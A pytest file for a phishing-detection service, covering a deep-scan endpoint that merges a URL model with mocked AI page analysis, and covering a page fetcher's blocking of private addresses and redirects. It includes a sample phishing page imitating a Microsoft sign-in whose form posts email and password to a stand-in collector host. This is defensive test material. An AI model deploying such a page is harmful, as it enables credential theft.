"""Deep scan: page fetch + AI analysis, combined with the URL model (all offline)."""

from pathlib import Path

import pytest

from app import create_app
from app.routes import predict_routes
from app.services import page_fetcher
from app.services.ai_page_analyzer import AiUnavailableError
from app.services.page_fetcher import FetchedPage
from app.services.site_checker import SiteCheckResult
from tests.test_api import _write_sample_artifacts

PHISH_HTML = """<html><head><title>Microsoft account</title></head><body>
<p>Unusual sign-in. Verify within 24 hours.</p>
<form action="https://collect.bad.example/p.php" method="post">
<input name="email"><input type="password" name="passwd"></form></body></html>"""


@pytest.fixture
def client(tmp_path: Path, monkeypatch):
    monkeypatch.setattr(
        predict_routes,
        "resolve_host",
        lambda host: {"host": host, "ip": "93.184.216.34", "resolved": True, "geo": None},
    )
    monkeypatch.setattr(
        predict_routes,
        "check_site",
        lambda url, network=None: SiteCheckResult(True, "reachable", "ok", 200),
    )
    monkeypatch.setattr(
        predict_routes,
        "fetch_page",
        lambda url: FetchedPage(
            ok=True, requested_url=url, final_url=url, status=200,
            content_type="text/html", html=PHISH_HTML,
        ),
    )
    artifact_file = tmp_path / "model_artifacts.json"
    _write_sample_artifacts(artifact_file)
    return create_app(artifacts_path=artifact_file).test_client()


def _ai(verdict):
    return lambda url, page, signals: {
        "verdict": verdict, "riskScore": 90 if verdict == "phishing" else 10,
        "impersonatedBrand": "Microsoft" if verdict == "phishing" else None,
        "reasons": ["r"], "summary": "s", "model": "claude-opus-5-5",
    }


def test_ai_phishing_overrides_a_safe_url_verdict(client, monkeypatch):
    monkeypatch.setattr(predict_routes, "analyze_page", _ai("phishing"))
    body = client.post("/api/deep-scan", json={"url": "https://docs.github.com/x"}).get_json()
    assert body["trustedDomain"]["domain"] == "github.com"
    assert body["predictedLabel"] == 1
    assert body["verdictSource"] == "ai_page_analysis"
    assert body["deepScan"]["status"] == "analyzed"
    assert body["deepScan"]["flaggedBy"] == ["ai_page_analysis"]
    assert body["deepScan"]["page"]["hasPasswordField"] is True
    assert body["deepScan"]["page"]["forms"][0]["external"] is True


def test_ai_cannot_clear_a_url_the_model_flagged(client, monkeypatch):
    monkeypatch.setattr(predict_routes, "analyze_page", _ai("legitimate"))
    url = "http://secure-login.verify-account.bank-update.example/signin?id=1&x=2"
    first = client.post("/api/predict", json={"url": url}).get_json()
    body = client.post("/api/deep-scan", json={"url": url}).get_json()
    assert body["predictedLabel"] == first["predictedLabel"]
    if first["predictedLabel"] == 1:
        assert body["deepScan"]["flaggedBy"] == ["url_model"]


def test_ai_unavailable_returns_503(client, monkeypatch):
    def boom(*args):
        raise AiUnavailableError("not set up")

    monkeypatch.setattr(predict_routes, "analyze_page", boom)
    res = client.post("/api/deep-scan", json={"url": "https://example.org"})
    assert res.status_code == 503
    assert res.get_json()["code"] == "AI_UNAVAILABLE"


def test_empty_page_skips_ai(client, monkeypatch):
    monkeypatch.setattr(
        predict_routes,
        "fetch_page",
        lambda url: FetchedPage(ok=False, requested_url=url, final_url=url, error="blocked"),
    )

    def never(*args):
        raise AssertionError("AI must not be called without page content")

    monkeypatch.setattr(predict_routes, "analyze_page", never)
    body = client.post("/api/deep-scan", json={"url": "https://example.org"}).get_json()
    assert body["deepScan"]["status"] == "page_unavailable"
    assert body["deepScan"]["ai"] is None


def test_fetcher_never_contacts_private_addresses(monkeypatch):
    monkeypatch.setattr(page_fetcher, "lookup_ipv4", lambda host: "10.0.0.5")

    def fail(*args, **kwargs):
        raise AssertionError("must not connect")

    monkeypatch.setattr(page_fetcher, "_PinnedHTTPConnection", fail)
    monkeypatch.setattr(page_fetcher, "_PinnedHTTPSConnection", fail)
    page = page_fetcher.fetch_page("http://intranet.example/")
    assert page.ok is False
    assert "non-public" in page.error


def test_fetcher_blocks_redirect_to_private_address(monkeypatch):
    ips = {"public.example": "93.184.216.34", "internal.example": "192.168.1.1"}
    monkeypatch.setattr(page_fetcher, "lookup_ipv4", lambda host: ips.get(host))

    class FakeResponse:
        status = 302

        def getheader(self, name, default=None):
            return "http://internal.example/admin" if name == "Location" else default

    class FakeConn:
        def __init__(self, *args, **kwargs):
            pass

        def request(self, *args, **kwargs):
            pass

        def getresponse(self):
            return FakeResponse()

        def close(self):
            pass

    monkeypatch.setattr(page_fetcher, "_PinnedHTTPConnection", FakeConn)
    page = page_fetcher.fetch_page("http://public.example/")
    assert page.ok is False
    assert page.redirects == ["http://internal.example/admin"]
    assert "non-public" in page.error
